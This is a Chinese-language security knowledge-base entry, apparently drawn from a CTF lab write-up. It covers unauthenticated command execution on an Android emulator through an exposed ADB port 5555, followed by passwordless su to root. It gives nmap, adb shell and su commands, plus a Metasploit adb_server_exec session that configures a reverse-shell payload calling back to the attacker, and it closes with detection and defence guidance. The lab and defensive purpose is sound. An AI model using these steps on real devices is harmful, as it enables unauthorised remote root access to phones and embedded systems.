---
id: mobile-android-adb-5555-exposed-shell-su-root
title: 暴露的 ADB 调试端口 5555：adb connect + adb shell 未授权命令执行，Android 4.4 模拟器 shell 用户无密码 su 提权 root
type: scenario
domain: mobile
path: mobile/android
technique: exposed-adb-tcp-5555-shell-su-root
tags:
- android
- adb
- adbd
- exposed-service
- remote-shell
- su
- privilege-escalation
- metasploit
- emulator
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1421
  verified_at: '2026-12-20T11:35:30+08:00'
  notes: 已对照原文全文与关键截图核对 nmap 5555/freeciv? 端口、adb connect/adb shell 的 uid=2000(shell)、无密码 su 提权 uid=0(root) 与 msf adb_server_exec 的 command stager 流程；未复现实测。
url: /docs/mobile/android/mobile-android-adb-5555-exposed-shell-su-root/
draft: false
kb_aliases:
- ADB 5555 未授权
- adb connect 远程 shell
- adb_server_exec
- Android 模拟器 su 提权
- adbd 暴露 TCP 5555
---

## 一句话结论

Android 设备/模拟器若把 adbd（ADB 调试守护进程）暴露在 TCP 5555 且不要求 RSA 授权，攻击者 `adb connect <ip>:5555` 后 `adb shell` 即可未授权执行命令（本例为 uid=2000(shell)）；Android 4.4 模拟器/调试镜像自带无密码 `su`，执行 `su` 即 uid=0(root)，可读取 /data/root 下答案。Metasploit 的 `exploit/android/adb/adb_server_exec` 也能自动化利用：连接 5555 的 adbd，经攻击机 HTTP（SRVPORT 8080）投递 command stager 到 /data/local/tmp 执行。

## 原理

- adbd 是 Android 调试桥守护进程，正常只在 USB/本机工作；一旦以 TCP 方式监听（模拟器与调试设备常见 5555，或 `persist.adb.tcp.port` 指定端口），任何能访问该端口的主机都能用 adb 客户端连上。
- adb 授权（设备端 RSA 弹窗，`ro.adb.secure`）在旧版本/调试构建（eng/userdebug 或模拟器镜像）上默认关闭：本例 `adb connect` 直接 `connected`，无需在设备上点“允许”。
- `adb shell` 默认以 shell 用户运行：`uid=2000(shell) gid=2000(shell)`，组含 graphics/input/log/adb/sdcard_rw/net_bt/inet 等——已能装应用、读外部存储、使用 adb 专属权限。
- 提权：Android 4.4 模拟器/调试镜像带有对 shell 用户免密的 `su`（su 直接切 uid=0），`su` 后 `id` 为 `uid=0(root) gid=0(root)`；正式 user 构建设备通常没有可用的 su，需另找本地提权。
- Metasploit `exploit/android/adb/adb_server_exec`：目标端口 RPORT 5555（ADB），攻击机本地起 HTTP 服务（SRVPORT 8080）作 command stager，把 payload 写入 `WritableDir /data/local/tmp/` 并执行；原文日志出现 `Connected to device ... ro.product.name=android_x86`、`Command executed, response: command=WRTE ...` 与 `Command Stager progress - 100.00% done`。
- 服务识别注意：`nmap -A` 对 5555 的识别是 `freeciv?`，不会提示 adb，需要按默认端口/手工 `adb connect` 验证；本例 8080 是 PHP cli server 5.5+（“Deface by Good Hackers”页面）、22000 是 Dropbear sshd 2014.66，都不是入口。

## 触发条件

- adbd 在 TCP 端口（常见 5555）对攻击者可达，且设备未要求 RSA 授权（`ro.adb.secure=0` 的调试/模拟器镜像），或设备端已授权过攻击者的 adb 公钥。
- 攻击者主机装有 adb（或 Metasploit 的 adb_server_exec 模块）。
- 需要 root 时：镜像/构建中存在对 shell 用户免密的 `su`（Android 4.4 模拟器、userdebug/eng 镜像常见）。
- 端口不被防火墙/网络策略阻断。

## 利用步骤

1. `arp-scan -l` 发现主机，`nmap -p- -A <ip>` 看到 5555/tcp open（Nmap 可能标 freeciv?）、8080/tcp（PHP cli server）、22000/tcp（Dropbear sshd）。
2. `adb connect <ip>:5555` 确认 `connected to <ip>:5555`。
3. `adb shell` 进入 shell；`id` 确认 `uid=2000(shell)`。
4. `su` → `id` 变 `uid=0(root)`；`cd /data` → `cd root` → `ls` → `cat flag.txt`（原文得到 ANDROID{u_GOT_root_buddy}）。
5. 或在 Metasploit 用 `exploit/android/adb/adb_server_exec`：set RHOST/RPORT 5555/SRVPORT 8080/WritableDir /data/local/tmp、payload（linux/armle/shell_reverse_tcp，架构需匹配设备）、LHOST/LPORT（原文把 4444 改为 3333），exploit 后看 Connected to device / Command executed / Stager 100%。

## PoC

```bash
nmap -p- -A <target>
# 5555/tcp open freeciv?
# 8080/tcp open http PHP cli server 5.5 or later
# 22000/tcp open ssh Dropbear sshd 2014.66

adb connect <target>:5555
adb shell
# uid=2000(shell) gid=2000(shell) groups=1003(graphics),1004(input),1007(log),1011(adb),1015(sdcard_rw),...@x86:/ $
su
id
# uid=0(root) gid=0(root)
cd /data/root && ls && cat flag.txt
```

```text
msf6 > use exploit/android/adb/adb_server_exec
msf6 exploit(android/adb/adb_server_exec) > set RHOST <target>
msf6 exploit(android/adb/adb_server_exec) > set RPORT 5555
msf6 exploit(android/adb/adb_server_exec) > set SRVPORT 8080
msf6 exploit(android/adb/adb_server_exec) > set payload linux/armle/shell_reverse_tcp
msf6 exploit(android/adb/adb_server_exec) > set LHOST <attacker>
msf6 exploit(android/adb/adb_server_exec) > set LPORT 3333
msf6 exploit(android/adb/adb_server_exec) > exploit
[*] <target>:5555 - Connecting to device...
[+] <target>:5555 - Connected to device: ... ro.product.name=android_x86; ro.product.model=VMware Virtual Platform...
[+] <target>:5555 - Command executed, response: command=WRTE ...
[*] <target>:5555 - Command Stager progress - 100.00% done (1338/1338 bytes)
```

## 变体与关联

- 变体：ADB TCP 端口不一定是 5555，可由 `persist.adb.tcp.port` 自定义（如 7628），需从 build.prop 或扫描确认，见 [[mobile-android-adbd-tcp-userdebug-root]]。
- 变体：adbd 以 root 运行时 `adb shell` 直接 uid=0，无需 su；user 构建 `ro.adb.secure=1` 且未授权时，`adb connect` 会被设备端 RSA 弹窗拦住，需已授权公钥或换入口。
- 关联：[[mobile-android-adbd-tcp-userdebug-root]]（随身 WiFi 暴露 adbd TCP 7628 + userdebug 免授权直接 root）、[[iot-vehicle-adb-special-mode-password-root]]（车机特殊口令开 ADB 后提权）、[[mobile-android-rootavd-magisk-avd-snapshot-persist]]（模拟器 root）。
- 边界：原文用 msf 模块执行到 command stager 100%，但未展示反弹 shell 会话，实际 shell 来自 `adb connect` + `adb shell`；且目标为 android_x86 却选了 linux/armle payload，实操时 payload 架构需与设备一致。无 su 的 user 构建只能拿到 shell 级权限。

## 检测与防御

- 防御：生产构建关闭 adbd TCP（仅 USB 调试，默认关闭）、`ro.adb.secure=1`；模拟器/调试镜像不要暴露到不可信网络；正式镜像不内置免密 su。
- 检测：资产扫描 5555/5037/7628 等 ADB 端口；主机侧出现 adb 协议连接；设备侧审计 `adb_keys`、异常 `shell:` 服务调用与 su 使用。
- 响应：断开 TCP adb（`setprop service.adb.tcp.port ""`/关闭网络 ADB）、清空 `~/.android/adbkey` 对应授权、排查是否被安装持久化应用或篡改系统分区。
